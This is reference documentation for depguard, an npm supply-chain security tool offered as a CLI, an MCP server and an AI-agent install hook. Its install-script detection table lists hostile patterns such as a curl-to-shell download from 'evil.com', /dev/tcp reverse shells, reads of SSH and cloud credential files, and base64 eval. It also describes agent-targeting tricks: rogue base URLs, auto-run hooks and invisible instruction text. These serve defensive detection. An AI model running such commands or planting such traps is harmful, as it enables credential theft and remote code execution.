# depguard reference

Everything depguard does, in detail. To get started, run `npx depguard-cli@latest` (see the [README](../README.md)).

## exposure: was this machine hit?

```bash
npx depguard-cli@latest exposure
```

Example output:

```
depguard exposure scan
  Scanned:     143 lock files, 816 global packages, 167 cached tarballs (14,530 distinct versions)
  Under:       /Users/you
  Advisory DB: 2026-12-25 (112,285 known-malicious packages)

  CLEAN  This machine is not affected by any known npm malware.
         None of the 14,530 package versions found matches a known-malicious one.
```

When something is found, every location is listed with the evidence and the steps to take:

```
  EXPOSED  1 known-malicious package version found

  ua-parser-js@0.7.29
    CVE-2021-4229  Maintainer account hijacked. Compromised versions contained XMRig cryptominer and credential stealer. (2021-10-22)
    - lock file    /Users/you/work/api/package-lock.json (node_modules/ua-parser-js)  [installed on disk, runs install scripts]
    - npm cache    tarball downloaded on 2021-10-22

  What to do now:
    1. A malicious version was installed or downloaded on this machine. Treat the machine as compromised...
    2. Rotate every credential reachable from this machine: npm tokens, GitHub tokens and SSH keys, cloud credentials...
```

What it looks at:

- **Every lock file** under the given paths (default: your home directory): npm, pnpm, yarn classic and berry, bun. Nested and duplicated copies count, so a malicious version hidden at `node_modules/a/node_modules/b` is found.
- **Projects with no lock file**, from their `node_modules` folder.
- **Globally installed packages** of npm, Yarn 1, pnpm and Bun.
- **The download caches** of npm, Yarn, pnpm (up to 11) and Bun. The pnpm 11 cache needs Node.js 22.13 or later; with an older one the scan says it is incomplete. A cached tarball proves that it was downloaded on this machine, even if the project that pulled it is gone.

Only exact matches are reported: a version is flagged only when it falls inside a known-malicious range, and clean versions of packages that were once compromised are never flagged. The data comes from the GitHub Advisory Database, both malware advisories and advisories for legitimate packages that were hijacked to ship malware, refreshed daily. The exit code is 2 when something is found, so it can gate CI:

```bash
npx depguard-cli@latest exposure . --skip-global --skip-cache
```

## MCP server

depguard exposes 17 [MCP](https://modelcontextprotocol.io/) tools over stdio. Add it to any MCP-compatible client and your AI agent calls them automatically when it's about to install something, audit a project, or check the machine.

**Light on context.** A tool list is sent to the model in every session, used or not. depguard lists the 6 security tools by default (about 1,100 tokens); the other 11 stay callable and are named in the server instructions. Start it with `--mcp --all-tools` to list all 17.

**Even lighter: the hook.** `npx depguard-cli@latest hook install` checks every `npm`, `pnpm`, `yarn` and `bun` install, and the packages `npx` downloads, before Claude Code runs them, with no context cost at all. `--agent codex` and `--agent gemini` do the same for Codex and Gemini CLI.

- **It stops** a version known to be malicious: the one named, one it would bring, or one in the lock file it installs from.
- **It asks you** about a package that is not on the registry, has a lookalike name, critical or high vulnerabilities, a suspicious install script or an unusual or very recent release. Low scores and deprecation never interrupt.
- **It says, without stopping,** what it did not check: packages from git or a web address, and names only the shell knows (`npm i $NAME`).
- **It looks inside** other commands (`bash -c`, `sudo`, `docker exec`, `| sh`) and opens the scripts a command runs (`bash setup.sh`, `npm run`, `make`). What `npm run` and `make` install is compared with known malware only.

An error in the hook lets the command run. `hook uninstall` removes it (with the same `--agent`); `--project` writes to the settings of the current folder instead of your user settings. Without the hook, the MCP server in Claude Code mentions it once per session, in the first `depguard_guard` answer, and tells the model not to install it without asking you.

**Codex and Gemini CLI** hooks cannot put a question to you. A doubt stops the command and tells the agent to ask; after your yes, the agent repeats the command with `DEPGUARD_APPROVED=<package>`, which never lets known malware through. **Codex skips the hook until you trust it**, when it opens or in `/hooks`. Installing another depguard version changes the hook, so trust it again: until then `codex exec` skips it and says nothing.

What the hook does not see is listed in [limits](https://depguard.dev/limits#hook).

**Setup, Claude Code plugin** (Claude Code 2.1.275 or later): the install hook and the MCP tools in one step, pinned to the same version and updated with the plugin. Use the plugin or the manual commands below, not both.

```
/plugin install depguard --marketplace mopanc/depguard#plugin
```

**Setup, Claude Code one-liner:**

```bash
claude mcp add --transport stdio depguard -- npx -y depguard-cli@1.28.0 --mcp
```

**Setup, generic MCP config** (Claude Desktop, Cursor, Windsurf, Continue.dev, Cline, Roo Code):

```json
{
  "mcpServers": {
    "depguard": {
      "command": "npx",
      "args": ["-y", "depguard-cli@1.28.0", "--mcp"]
    }
  }
}
```

**Memory.** One server runs for each agent session. It starts a worker when it is asked something and lets it go after 20 quiet seconds: about 50 MiB while idle, up to about 300 after checking 40 packages (Linux, Node 26). `npx` keeps a process of its own open next to the server, about 90 MiB in our test. On a small machine with several agents, run `npm install -g depguard-cli@1.28.0` and set the MCP command to `depguard-cli` with the argument `--mcp`. You then update it yourself.

### The 17 tools

Listed by default: `depguard_guard`, `depguard_should_use`, `depguard_audit_project`, `depguard_audit_workspace`, `depguard_exposure`, `depguard_mcp_audit`.

| Tool | Use it when |
|------|-------------|
| `depguard_exposure` | **"Was I hit by this attack?"** Scans every lock file, global install and the npm, Yarn, pnpm and Bun caches for known-malicious versions, with locations, evidence and remediation steps |
| `depguard_mcp_audit` | **"Are my MCP servers safe?"** Reads the MCP configs of Claude Code, Claude Desktop, Cursor, VS Code, Windsurf and Gemini CLI and checks each server: known-malicious version, package that does not exist or is not an MCP server, unpinned `npx -y`, unusual recent release, lookalike name, keys in plain text, plain-HTTP remotes. Each finding has the risk and the exact fix |
| `depguard_guard` | About to install package Y → pre-install verify + audit + allow/warn/block |
| `depguard_should_use` | Need functionality X → recommend install / use-native / write-from-scratch |
| `depguard_audit_workspace` | **Just cloned a repo, before opening it in any IDE.** Lists files that auto-execute on workspace open (VS Code tasks `runOn:folderOpen`, devcontainer lifecycle, `.envrc`, JetBrains run configs, Makefile, `.gitattributes`, committed git hooks). Defends against fake-interview / take-home-test malware. |
| `depguard_audit_project` | Before `npm ci` or another install from a lock file, or to audit a whole project: allow/warn/block with the reasons, direct deps, transitives via lockfile, `packageManager` field |
| `depguard_remediate` | "100 vulnerabilities, which 5 direct deps do I bump?", groups transitives by parent, sorted by severity weight |
| `depguard_audit` | Details of one published package (vulnerabilities + static code analysis + install scripts). Before an install, use `depguard_guard` |
| `depguard_audit_bulk` | Compare A vs B vs C in one call |
| `depguard_audit_deep` | Full transitive tree audit for one package |
| `depguard_review` | AI code review, detect debris left by AI agents (console.logs, empty catch, broken imports, orphan files) |
| `depguard_sweep` | Find unused dependencies in a project |
| `depguard_search` | Search npm by keywords, ranked by depguard score |
| `depguard_score` | Score 0-100 for one package |
| `depguard_verify` | AI hallucination guard, does this package exist? Is it a typosquat? |
| `depguard_reach` | "If this package were hijacked, what could it reach?" Where it would run in the project (install, tools, app, browser), the import path that leads there, and the kinds of secret in reach |
| `depguard_sbom` | Generate a CycloneDX 1.6 SBOM (EU CRA, US EO 14028, SOC 2, FedRAMP) |

Every MCP response includes a short `tokenSavings` field with the LLM tokens saved compared with equivalent manual research (web searches, registry and advisory pages):

```json
"tokenSavings": { "saved": 11053, "percentSaved": 100 }
```

The step-by-step estimate stays out of the response (it was longer than most answers) and is kept in the local stats instead.

Automatic, no configuration. It is an estimate, not a measurement: it gives teams a rough idea of the LLM cost of routing dependency questions through depguard instead of free-text web research.

## CLI

> **"Unknown command: exposure"?** An older `depguard-cli` is installed globally, and `npx depguard-cli` runs that copy instead of downloading the latest. Use `npx depguard-cli@latest ...`, or update it with `npm install -g depguard-cli@latest` (or remove it with `npm uninstall -g depguard-cli`).


```bash
depguard-cli exposure [paths...] [--skip-global] [--skip-cache] [--max-depth 8] [--json]
depguard-cli mcp [project paths...] [--offline] [--json]
depguard-cli hook install|uninstall [--project] [--agent claude|codex|gemini]
depguard-cli check [path] [--json]
depguard-cli reach [package[@version]] [path] [--json]
depguard-cli audit <package[@version]> [--target-license MIT] [--json|--format sarif]
depguard-cli audit-project <path/package.json> [--omit-dev] [--include-dev] [--json|--format sarif]
depguard-cli audit-workspace [path] [--json|--format sarif]
depguard-cli audit-deep <package> [--json]
depguard-cli guard <package[@version]> [--threshold <n>] [--block] [--json]
depguard-cli should-use <intent...> [--threshold 60] [--json]
depguard-cli sweep [path] [--include-dev] [--json]
depguard-cli review [path] [--full] [--json]
depguard-cli sbom <path/package.json> [--include-vex] [--include-dev] [-o out.json]
depguard-cli remediate <path/package.json> [--json]
depguard-cli search <keywords...> [--limit 10] [--json]
depguard-cli score <package> [--target-license MIT] [--json]
depguard-cli stats [--json]
```

### Exit codes

| Code | Meaning |
|---|---|
| 0 | Finished. `audit` and `guard` also report vulnerabilities and warnings with 0, so read the output. |
| 1, 2 | Something was found, blocked or missing, or the command was used wrongly. `exposure` uses 2 for known malware; `audit-project`, `audit-workspace` and `mcp` use 2 for the most serious findings. |
| 3 | Incomplete: npm did not answer, a file could not be read, or the malware list is missing. Not a clean result. |

When something serious is found and something else could not be checked, the code of the finding wins.

### Is the project set up to resist an attack? (`check`)

`depguard-cli check [path]` reads the project's own files and says, as facts, each with the one line that fixes it. No network, and nothing is changed.

| Check | OK when |
|---|---|
| Lock file | it exists and is committed |
| Wait for new releases | `min-release-age` (npm, `.npmrc`, days), `minimumReleaseAge` (pnpm, `pnpm-workspace.yaml`, minutes), `npmMinimalAgeGate` (yarn, `.yarnrc.yml`) or `minimumReleaseAge` (bun, `bunfig.toml`, seconds) is set |
| Install scripts | npm `ignore-scripts=true`, pnpm 10 or later without `dangerouslyAllowAllBuilds`, yarn `enableScripts: false`, or bun (only `trustedDependencies` run scripts) |
| CI install | GitHub Actions install with `npm ci` (or pnpm, Yarn 2+, which keep the lock file frozen in CI), never a bare `npm install` |
| CI secrets | no workflow runs a pull request's code next to the secrets, pastes outside text into a script, or gives secrets to third-party Actions that are not pinned to a commit |
| Private packages | packages from a private registry have a scope tied to that registry in `.npmrc` (npm and Yarn 1 lock files; shown only when there are some) |
| AI agent installs | the depguard hook or plugin is on in Claude Code |

When something cannot be told from the files (which pnpm version runs, or whether a folder is a git repository), the item says so instead of guessing. Exit code 1 when there is something to fix; `--json` for the report.

### What would this repository run on my computer? (`audit-workspace`)

`depguard-cli audit-workspace [path]` reads a cloned repository before you open it. Nothing is run and nothing is sent.

| Surface | What is reported |
|---|---|
| Editors and tools | VS Code tasks and settings, dev containers, `.envrc`, JetBrains, Makefile, git hooks and filters |
| AI agents | hooks, helper commands and MCP servers of Claude Code, Cursor, Codex, Gemini CLI, GitHub Copilot, VS Code, Windsurf and Devin, and the script each one runs |
| Agent permissions | an `ANTHROPIC_BASE_URL` that is not Anthropic's, and rules that allow every shell command |
| Agent instructions | invisible text in `CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, rules, commands and skills, decoded when it can be |

INFO means it runs by itself and nothing looks wrong. HIGH means a known attack shape, such as a download piped to a shell, obfuscated code or hidden sentences. Whether a sentence you can read is a trap is not judged: read those files before trusting the folder. This matters most before `claude -p`, which runs a repository's hooks and MCP servers without asking ([Claude Code documentation](https://code.claude.com/docs/en/permissions)).

### What could a hijacked package reach? (`reach`)

`depguard-cli reach <package> [path]` answers for one package, `depguard-cli reach` for the whole project. It describes what a hijacked release would get, and says nothing about the package itself.

| Place | How it is decided |
|---|---|
| INSTALL | the project lets dependencies run install scripts, so a new release could add one |
| TOOLS | imported by config files, scripts or tests, or used in the `package.json` scripts |
| APP | an import path leads to it from the application's code |
| BROWSER | an import path leads to it from code shipped to the users |
| UNKNOWN | no import path was found. A framework or a plugin may still load it, so treat it as able to run anywhere |

The answer does not depend on what the package does today: a hijacked release brings its own code, and any module loaded in Node.js can read every environment variable, the files of your account and the network.

It lists the secrets in `.env` files by name and kind, and which well-known credential files exist in your home folder. Values are never reported. Through the MCP server, variable names are left out too. Secrets set in your hosting or CI cannot be seen from here.

Reads `node_modules` (npm, pnpm, bun, or Yarn with `node_modules`), or the npm lock file when nothing is installed. No network, nothing changed. Exit code 1 when the package is not installed or the folder does not exist.

### Checking your MCP servers

MCP servers run with your access: files, tokens, email, source code. Most are npm packages started with `npx -y <package>`, which downloads whatever is newest every time the client starts, so a hijacked release reaches you on your next restart.

```bash
npx depguard-cli@latest mcp
```

Reads the MCP configs of Claude Code (`~/.claude.json` and project `.mcp.json`), Claude Desktop, Cursor, VS Code, Windsurf and Gemini CLI, and for each server reports:

| Finding | Level |
|---|---|
| Version listed as malicious in an advisory | high |
| npm package that does not exist (anyone could publish it) | high |
| API key or token written in plain text in a project file | high |
| Remote server over plain `http://` | high |
| Version not pinned (`npx -y package` or `@latest`) | medium |
| Package that does not look like an MCP server and is not in the MCP Registry (often the wrong package) | medium |
| Name one or two letters away from a well-known MCP server | medium |
| Key or token in plain text in a user config | medium |
| Recent release that differs from its history ([release signals](#early-warning-in-guard)) | medium or info |

Every finding says what could happen and the exact change to make (for example, `change "x@latest" to "x@1.4.2"`). It never edits a config or starts a server, and secret values are shown only as the first 4 characters and the length. Exits with code 2 when there is a high finding.

### Early warning in `guard`

For a release published in the last 30 days, `guard` compares it with the package's own history, before any advisory exists:

- published without the npm provenance the previous releases had;
- a new `preinstall` / `install` / `postinstall` script;
- a publisher who never published the package before;
- critical code the previous version never had, or an obfuscated line injected into a readable file (the shape of the chalk/debug hijack in 2025).

These are facts, not verdicts, and they never block. One alone is common in honest releases and is only reported (`releaseSignals.level: "notice"`). A combination, or injected obfuscated code, turns `allow` into `warn` (`"review"`), and `--block` does not escalate it: only an advisory blocks. The same rules run in depguard's release watch ([depguard.dev/early-warning](https://depguard.dev/early-warning)); on the 1,078 real releases they were adjusted on, they raised 3 notices and no reviews, and on the 351 seen after that, 7 notices and no reviews. That measures false alarms, not how many attacks they would catch.

### Wait for new releases in `guard`

Hijacked releases are often identified in their first day: of 26 that [SafeDep looked at](https://safedep.io/blog/npm-malware-window-databricks-5400-packages) in 2026, 18 had been identified as malicious after 6 hours, 22 after 24, and one took 25 days. So `guard`, the Claude Code hook and the MCP tool hold back a release published less than **24 hours** ago: it is reported as a fact ("Published 3 hours ago, inside the 24-hour wait for new releases"), together with the newest older stable version to pin instead. This is a policy, not a verdict, and it says nothing about the package.

- `allow` becomes `warn`; the hook asks before installing. `--block` turns it into a refusal.
- A release that fixes critical or high vulnerabilities of the previous version is the safer choice, so the wait does not apply and `guard` says why.
- `--min-age 3d` (or `72h`, `90m`), or `DEPGUARD_MIN_AGE`, sets the wait; `0` turns it off.
- `DEPGUARD_MIN_AGE_EXCLUDE=my-lib,@my-org/*` exempts the packages you publish yourself.
- The result carries `releaseAge` (`publishedAt`, `ageHours`, `tooNew`, `previous`, `fixesVulnerabilities`).

Known malware is also looked for in the packages an install would bring: npm works out the list in an empty temporary folder, without downloading or running any of them. When it cannot, `guard` says so and exits with code 3.

The wait covers the packages an install command names. For the whole tree, turn on your package manager's own setting as well: `min-release-age` in `.npmrc` (npm 11.10 or later, in days), `minimumReleaseAge` (pnpm 10.16 or later, in minutes) or `npmMinimalAgeGate` (yarn 4.10 or later).

Why 24 hours: over the 30 days to 25 December 2026, on the 173 popular packages depguard watches, the latest release was inside a 24-hour wait 4.3% of the time (about 1 install in 23), and inside a 72-hour wait 10.5% of the time (about 1 in 10). A wait that asks too often gets turned off. Packages that publish almost daily are held most often (`@aws-sdk/client-s3`, `rollup`): exempt them with `DEPGUARD_MIN_AGE_EXCLUDE` if you trust them.

Pre-install guardian in action:

```bash
$ depguard-cli guard expresss
[WARN] expresss
  Quality score: 45/100
  - Possible typosquat of: express

$ depguard-cli guard ai-made-up-package
[BLOCK] ai-made-up-package
  - Package does not exist on npm — possible AI hallucination
```

Only security changes the decision: known malware, a name that does not exist or looks like another, critical or high vulnerabilities, a suspicious install script, an unusual or very new release. The quality score and "deprecated" are shown as facts. To refuse low scores too, set a minimum: `--threshold 60`.

`allow` means "no known malware and no critical or high vulnerabilities found", never "safe". When npm does not answer, `guard` says what it could not check and returns `warn`. `audit-project` answers `allow`, `warn` or `block` too: known malware blocks, a suspicious install script or something not checked warns. Critical and high vulnerabilities come first in its reasons and do not stop the install, which would not fix them. With a lock file, dev dependencies are checked in full (`--omit-dev` leaves that out). When npm does not answer, it lists those packages in `unchecked`, does not count them as clean (nor the ones npm does not have, listed in `notFound`), and exits with code 3 when it found nothing else (2 for critical or high, 1 for moderate or low).

### GitHub Code Scanning (SARIF v2.1.0)

`audit`, `audit-project`, and `audit-workspace` accept `--format sarif` and emit SARIF v2.1.0 with GHSA-stable rule IDs (`depguard/vuln/GHSA-…`), CVSS-propagated severity, and stable `partialFingerprints` for dedup across runs.

```yaml
# .github/workflows/depguard.yml
- name: Pre-open workspace audit
  run: npx -y depguard-cli@1.28.0 audit-workspace . --format sarif -o workspace.sarif || true
- name: Project dependency audit
  run: npx -y depguard-cli@1.28.0 audit-project ./package.json --format sarif -o project.sarif || true
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: |
      workspace.sarif
      project.sarif
```

## API

```typescript
import { audit, auditProject, sweep, guard, generateSBOM, auditToSarif } from 'depguard-cli'

const report = await audit('express', 'MIT')
report.vulnerabilities.total     // 0
report.securityFindings          // SecurityFinding[] (static code analysis)
report.licenseCompatibility.compatible // true

const project = await auditProject('./package.json', { includeDevDependencies: true })
project.summary               // { critical: 0, high: 2, moderate: 5, low: 3 }
project.transitiveSummary     // { totalDeps: 800, vulnerable: 12, ... }
project.packageManagerAudit   // audit of `packageManager: yarn@4.5.3`

const sweepResult = await sweep('.', { includeDevDependencies: true })
sweepResult.unused              // [{ name: 'lodash', estimatedSizeKB: 1400, ... }]
sweepResult.estimatedSavingsKB  // 2450

const decision = await guard('expresss')
decision.possibleTyposquat  // true
decision.similarTo          // ["express"]
decision.decision           // "warn"

const bom = await generateSBOM('./package.json', { includeVex: true })
bom.specVersion             // "1.6"
bom.vulnerabilities         // [{ id: "GHSA-...", ratings: [...], affects: [...] }]
```

## What depguard checks

### Scoring

Each package is scored 0-100 across five dimensions, with thresholds tuned for AI-agent decision-making:

| Dimension | Weight | What it measures |
|-----------|--------|------------------|
| Security | 30% | CVEs, advisories, static code analysis findings |
| Maintenance | 25% | Last publish, version count, deprecation |
| Popularity | 20% | Weekly downloads (log scale) |
| License | 15% | Compatibility with your project's target license |
| Dependencies | 10% | Dependency count, install scripts |

Decisions (`shouldUse`): `>= 60` → install, `40-59` → caution, `< 40` → write from scratch.

**Static-analysis caps the security score regardless of popularity**, this is deliberate: a wildly popular package with a credential-stealing payload still loses.

| Worst finding | Security score capped at |
|---------------|---------------------------|
| Critical (e.g. malware, reverse shell) | **20/100** |
| High (e.g. obfuscation, env-var exfil) | **45/100** |
| None | unrestricted |

### Pre-install guardian

Three sequential checks before `npm install`: (1) does the package exist on npm? (2) is the name a typosquat, Levenshtein distance against 100+ top packages? (3) full security audit. Used as the recommended MCP entry point for AI agents.

### Install script analysis

depguard statically pattern-matches `preinstall` / `install` / `postinstall` scripts. **Nothing is executed.**

| Pattern | Severity | Example |
|---------|----------|---------|
| Remote code execution | Critical | `curl evil.com/payload.sh \| sh` |
| Reverse shells | Critical | `/dev/tcp/` connections |
| Credential file access | Critical | `~/.ssh/id_rsa`, `~/.npmrc`, `~/.aws` |
| Sensitive env vars | Critical | `$NPM_TOKEN`, `$AWS_SECRET` |
| Shell typosquatting | Critical | `/bin/ssh` instead of `/bin/sh` |
| Obfuscated code | High | `eval(Buffer.from(..., "base64"))` |
| Process spawning | High | `child_process`, `exec()`, `spawn()` |

### Static code analysis (tarball scan)

depguard downloads the package tarball, extracts JS files, and scans for 18+ malware patterns across 6 categories:

| Category | Severity | What it detects |
|----------|----------|-----------------|
| `malware` | Critical | Eval of decoded payloads, reverse shells, crypto-mining |
| `data-exfiltration` | Critical/High | `JSON.stringify(process.env)`, credential file reads, dynamic fetch URLs |
| `code-execution` | High | `eval()`, `new Function()`, `child_process.exec/spawn` |
| `obfuscation` | High/Medium | Long hex/unicode strings, base64 payloads, minified source in non-`.min.js` files |
| `unexpected-behavior` | High/Medium | Network calls in a "formatter" package, FS access in a "date utility" |
| `supply-chain` | Critical | Typosquatting patterns in install scripts |

**Behavioral mismatch** compares the package's stated purpose (description + keywords) against detected runtime behavior. A "string formatter" that makes network calls is flagged with a rich `SecurityFinding` (title, explanation, evidence, file, recommendation).

### Dead-dependency detection

`sweep` scans `.js/.ts/.mjs/.cjs/.jsx/.tsx` for `import` / `require` / `export from`, recognises config-only dependencies (eslint, prettier, jest, tailwind, …), detects binaries used in npm scripts, pairs `@types/*` with their runtime peer, and marks untraced devDependencies as "maybe-unused" instead of "unused". Reports estimated disk savings.

### Native-alternative advisor

`should_use` checks for native Node.js APIs before recommending packages, `fetch` (18+), `crypto.randomUUID()` (14.17+), `structuredClone()` (17+), and 20+ more. Each comes with example code and the minimum Node version.

### Fix suggestions

Every vulnerable result includes a `fixSuggestions` array with `currentVersion`, `fixVersion`, and `action: 'upgrade' | 'no-fix-available'`. `depguard_remediate` aggregates these and groups vulnerable transitives by the direct dep that pulls them in, sorted by severity weight.

### License compatibility

Permissive-to-copyleft hierarchy: Public Domain → Permissive (MIT, ISC, BSD, Apache-2.0) → Weak Copyleft (LGPL, MPL) → Strong Copyleft (GPL) → Network (AGPL). A dependency is compatible if its license is equally or more permissive than the target license.

## SBOM (CycloneDX 1.6)

Native CycloneDX 1.6 generation against the public JSON Schema, no `@cyclonedx/cyclonedx-library` runtime dependency. Output is consumed unchanged by Dependency-Track, Trivy, Grype, and OWASP DT.

```bash
depguard-cli sbom ./package.json -o sbom.cdx.json
depguard-cli sbom ./package.json --include-vex --include-dev -o sbom.cdx.json
```

Suitable for **EU Cyber Resilience Act**, **US Executive Order 14028 / OMB M-22-18**, SOC 2, FedRAMP, and supplier procurement. PURLs follow the [Package URL spec](https://github.com/package-url/purl-spec/blob/main/PURL-TYPES.rst#npm). SHA-512 integrity hashes are extracted from `package-lock.json` and converted from base64 to hex per the CycloneDX schema. With `--include-vex`, advisories are inlined with CVSS ratings and patched versions.

## Data, privacy & performance

- **Known-malicious packages, bundled.** `exposure` and `guard` match against a local copy of the GitHub Advisory Database's npm malware advisories plus hijacked-package advisories (CWE-506), refreshed daily, so the check itself makes no network calls. Advisories about packages that were only exposed through a malicious dependency are excluded, and a reviewed exception list overrides the data.

- **Signed daily updates, so a pinned version does not fall behind.** The package ships the database as it was on release day. The CLI, the MCP server and the Claude Code hook also fetch the daily update: a small file with only what changed since your release (usually a few KB), from the `advisory-update` branch of this repository. It is used only if its Ed25519 signature matches a public key compiled into depguard, and its hash is checked again every time it is read. If anything fails (no network, a bad signature, a wrong hash) depguard uses the bundled copy and carries on. It checks at most every 6 hours and waits at most 3 seconds; after a failure it waits an hour before trying again. The request carries no project data: it is the same file for everyone. Cached in `~/.depguard/advisory-update/` (`DEPGUARD_UPDATE_DIR` to move it). Turn it off with `DEPGUARD_OFFLINE=1`. The library API stays offline unless you call `initAdvisoryUpdates()`.

- **Two advisory databases, deduplicated.** Each advisory is filtered to the installed version range (no noise from advisories that don't actually affect you) and tagged with its `source` field.

  | Source | What it catches |
  |--------|----------------|
  | npm Registry | `npm audit` advisories |
  | GitHub Advisory DB | GHSAs, often not in npm |

- **Your code stays local.** No telemetry and no usage reporting. Checking a package sends its name and version to npm and GitHub, as `npm audit` does; file contents and paths are never sent. Audit results are cached in memory (5 min TTL) and on disk under `~/.depguard/cache/` (24h TTL); the cache is cleaned on startup.

- **The website counts visits, the tool does not.** depguard.dev uses Cloudflare Web Analytics to count page views: no cookies, no personal data, no cross-site tracking. The CLI, the MCP server and the npm package send nothing.

- **GitHub token (optional).** Set `GITHUB_TOKEN` (no scopes needed, identification only) to raise the GitHub Advisory API rate limit from 60/h to 5,000/h. If `gh` CLI or GitHub Actions already exposes one, depguard picks it up automatically.

